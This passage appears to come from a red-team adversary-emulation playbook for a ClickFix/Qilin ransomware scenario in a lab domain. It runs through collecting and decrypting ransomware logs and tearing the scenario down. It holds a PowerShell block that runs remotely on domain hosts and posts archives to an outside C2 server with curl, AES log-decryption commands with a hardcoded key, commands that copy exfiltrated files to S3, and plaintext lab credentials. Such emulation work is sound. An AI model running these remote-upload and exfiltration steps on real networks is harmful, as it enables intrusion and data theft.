### Procedures

- ☣️ Return to your Kali RDP session and return to the Guacamole session to the
domain controller in Firefox. Close the Guacamole tab *without* signing out
(this will avoid the logs being deleted).

- ☣️ Return to the SSO dashboard in Kali Firefox. Sign out and close Firefox.

- Return to your RDP session to the jumpbox and open your RDP session to the
domain workstation `dimetrodon`. Close all open windows and sign out of the RDP
session. Once you are back to the RDP session to the jumpbox, create a new RDP
session to the domain controller `triceratops (10.22.3.100)` as the Evals Domain
Admin

  | Destination | Username | Password
  |  - | - | -
  | triceratops.islanublar.net | islanublar\evals_domain_admin | Horizon-Thunder

- In the RDP session to the domain controller, open an elevated PowerShell
terminal and run the following command to grab the ransomware logs from each
affected Windows host in the environment, zip them into a individual archives,
and upload them to the Kali C2 server.

  ```psh
  $computers="mammoth","triceratops","stego","dimetrodon","pterodactyl","megalo","cerato";
  Invoke-Command -ComputerName $computers -ScriptBlock {
      Write-Host "Uploading Qilin logs for $(hostname)";
      $baseTmpPath="C:\Users\esattler\AppData\Local\Temp\BLOG";
      $foundLogs = $true;
      if (-not (Test-Path "$baseTmpPath")) {
          $foundLogs = $false;
          for ($i = 0; $i -le 5; $i++) {
              $baseTmpPath = "C:\Users\esattler\AppData\Local\Temp\$i\BLOG";
              if (Test-Path "$baseTmpPath") {
                  $foundLogs = $true;
                  break;
              }
          }
      }
      if ($foundLogs) {
          Compress-Archive -Path "$baseTmpPath\*.log" -DestinationPath "$baseTmpPath\logs.zip" -force;
          $sourceZip = "@" + "$baseTmpPath\logs.zip";
          curl.exe -k -X POST --fail --silent --show-error https://evals-preflights.org/uploads -H "filename:barylogs_$(hostname).zip" --data-binary "$sourceZip";
      } else {
          Write-Host "ERROR: could not find Qilin logs for $(hostname)";
      }
  }
  ```

- Switch to your Kali RDP session and open a new bash terminal. Run the following
command to unzip the ransomware log archives, combine each host's log files, and
decrypt the logs.

  ```bash
  sudo chown -R op1 /opt/kalidev/clickfix_qilin/Resources/controlServer/files;
  cd /opt/kalidev/clickfix_qilin/Resources/controlServer/files;
  python3 -m venv .venv
  source .venv/bin/activate
  pip3 install pycryptodome
  hostlist=("mammoth" "triceratops" "stego" "dimetrodon" "pterodactyl" "megalo" "cerato")
  for target in "${hostlist[@]}"; do
      unzip -q barylogs_${target}.zip -d barylogs_${target};
      mv "barylogs_${target}/BThreadId(1).log" barylogs_${target}/mainthread.log.enc;
      cat barylogs_${target}/BThreadId*.log > barylogs_${target}/otherthreads.log.enc;
      python3 /opt/kalidev/clickfix_qilin/Resources/log_decryptor/aes_base64_log_decryptor.py --aes-256-ctr -k 91f258221da23ff84762412be0e912724089aa8d46d44580962200076eb072e3 -i barylogs_${target}/otherthreads.log.enc -o ${target}_otherthreads.log;
      python3 /opt/kalidev/clickfix_qilin/Resources/log_decryptor/aes_base64_log_decryptor.py --aes-256-ctr -k 91f258221da23ff84762412be0e912724089aa8d46d44580962200076eb072e3 -i barylogs_${target}/mainthread.log.enc -o ${target}_mainthread.log;
  done
  ```

- In the same terminal, run the following commands to verify ransomware success
based on the logs. Notify your team of any errors that appear in the output.

  ```bash
  grep "\[ERROR\]" *_mainthread.log *_otherthreads.log | egrep -v "Failed to encrypt and rename.*os error 5|(32)"
  ```

## End of Scenario

### Voice Track

Perform the following steps to tear down the ClickFix/Qilin scenario.

### Procedures

- On the Windows jumpbox `jumpbox (11.11.110.37)`, return to your RDP session to
the domain controller. Close all open windows and sign out of the RDP session to
the domain controller.

- Return to the SSO dashboard and sign out. Close out of the browser and any other
open windows on the jumpbox, and then sign out of your RDP session to the
jumpbox.

- Return to your Kali RDP session. Go to your rclone server terminal tab and press
Ctrl+C to stop the server and close the tab.

- From Kali, navigate to the terminal running the C2 server and terminate it via
'ctrl+c'. Then run the following commands to copy the logs and exfiltrated files
to the appropriate folder in the red team S3 bucket:

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  cd
  exec_date=$(date +"%Y%m%d")
  aws s3 cp /opt/kalidev/clickfix_qilin/Resources/controlServer/logs.txt s3://evals-red-storage/er8/default_vendor/clickfix_qilin_${exec_date}/c2_logs_${exec_date}.txt
  sudo rm -rf /opt/kalidev/clickfix_qilin/Resources/controlServer/files/.venv
  mkdir clickfix_qilin_${exec_date}
  mv /opt/kalidev/clickfix_qilin/Resources/controlServer/files/* clickfix_qilin_${exec_date}/
  aws s3 cp clickfix_qilin_${exec_date}/ s3://evals-red-storage/er8/default_vendor/clickfix_qilin_${exec_date} --recursive
  ```

- Close all terminal tabs via the 'exit' command. Then sign out of Kali
